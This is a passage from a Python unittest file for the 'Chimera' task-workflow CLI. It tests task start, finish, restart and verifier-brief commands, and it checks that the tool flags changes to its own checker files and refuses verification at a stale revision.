            rev = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            no_brief = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "ok", "--by", "verifier", "--revision", rev)
            self.assertEqual(no_brief.returncode, 2)
            self.assertIn("run `brief TASK-001 --role verifier`", no_brief.stderr)
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
            (root / "src/app.js").write_text("changed during verification\n", encoding="utf-8")
            stale = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "ok", "--by", "verifier", "--revision", rev)
            self.assertEqual(stale.returncode, 2)
            self.assertIn("Changed since the Verifier brief: src/app.js", stale.stderr)

    def test_v138_signoff_fixes_exact_placeholders_robust_announce_restart_and_siblings(self):
        feat = ("---\nid: FEAT-001\ntype: feature\ntitle: Cache\nsummary: Serve cached data offline.\nstatus: active\n"
                "owner: lead\n---\n\n# Feature\n\n## Behavior\nReplace with the cached value when the network is down.\n")

        def task(tid, title, owns):
            return (f"---\nid: {tid}\ntype: task\ntitle: {title}\nsummary: Fix it.\nstatus: ready\nowner: lead\n"
                    f"mode: standard\noutcome: Works.\nimplements: [FEAT-001]\nowns: [\"{owns}\"]\n"
                    "acceptance:\n- id: AC-1\n  source: [FEAT-001]\n  expect: Loader closes files.\n  method: manual\n---\n")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/product/FEAT-001.md").write_text(feat, encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-a.md").write_text(task("TASK-001", "Replace with-statement leak in loader", "src/**"), encoding="utf-8")
            (root / "knowledge/tasks/TASK-002-b.md").write_text(task("TASK-002", "Upgrade tooling", ".chimera/**"), encoding="utf-8")
            # Real content that merely starts like a template line is not a placeholder; corrupt announced.json is ignored
            (root / ".chimera/local").mkdir(parents=True, exist_ok=True)
            (root / ".chimera/local/announced.json").write_text("[]", encoding="utf-8")
            st = run_cli("--root", tmp, "start", "TASK-001", "TASK-002")
            self.assertEqual(st.returncode, 0, st.stdout + st.stderr)
            self.assertIn("haven't been shown yet: FEAT-001", st.stdout)

            # A sibling that owns .chimera/** covers a checker edit; the other task gets no integrity gap
            tool = root / ".chimera/chimera.py"
            tool.write_text(tool.read_text(encoding="utf-8") + "\n# upgraded\n", encoding="utf-8")
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertNotIn("checker or skill files changed", fin.stdout)

            # Without the sibling, restart is the documented exit after a deliberate upgrade
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-002", "cancelled").returncode in (0, 1, 2), True)
            (root / "knowledge/tasks/TASK-002-b.md").unlink()
            fin2 = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertIn("checker or skill files changed during this task: .chimera/chimera.py", fin2.stdout)
            self.assertIn("start --restart TASK-001", fin2.stdout)
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
            (root / ".chimera/local/announced.json").write_text("{bad", encoding="utf-8")
            rs = run_cli("--root", tmp, "start", "TASK-001", "--restart", "--reason", "upgraded Chimera")
            self.assertIn("Tell the user: restarted TASK-001", rs.stdout)
            self.assertIn("Chimera checker/skill files re-baselined: .chimera/chimera.py", rs.stdout)
            self.assertEqual(rs.returncode, 0, rs.stdout + rs.stderr)
            self.assertFalse((root / ".chimera/local/work/TASK-001/verifier-brief.json").exists())
            fin3 = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertNotIn("checker or skill files changed", fin3.stdout)

            # The Verifier must test at the revision its brief was generated for
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
            old = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            (root / "src").mkdir()
            (root / "src/loader.py").write_text("x = 1\n", encoding="utf-8")
            new = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            r = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "ok", "--by", "verifier", "--revision", new)
            self.assertEqual(r.returncode, 2)
            self.assertIn(f"brief was generated at rev {old}", r.stderr)

if __name__ == "__main__":
    unittest.main()
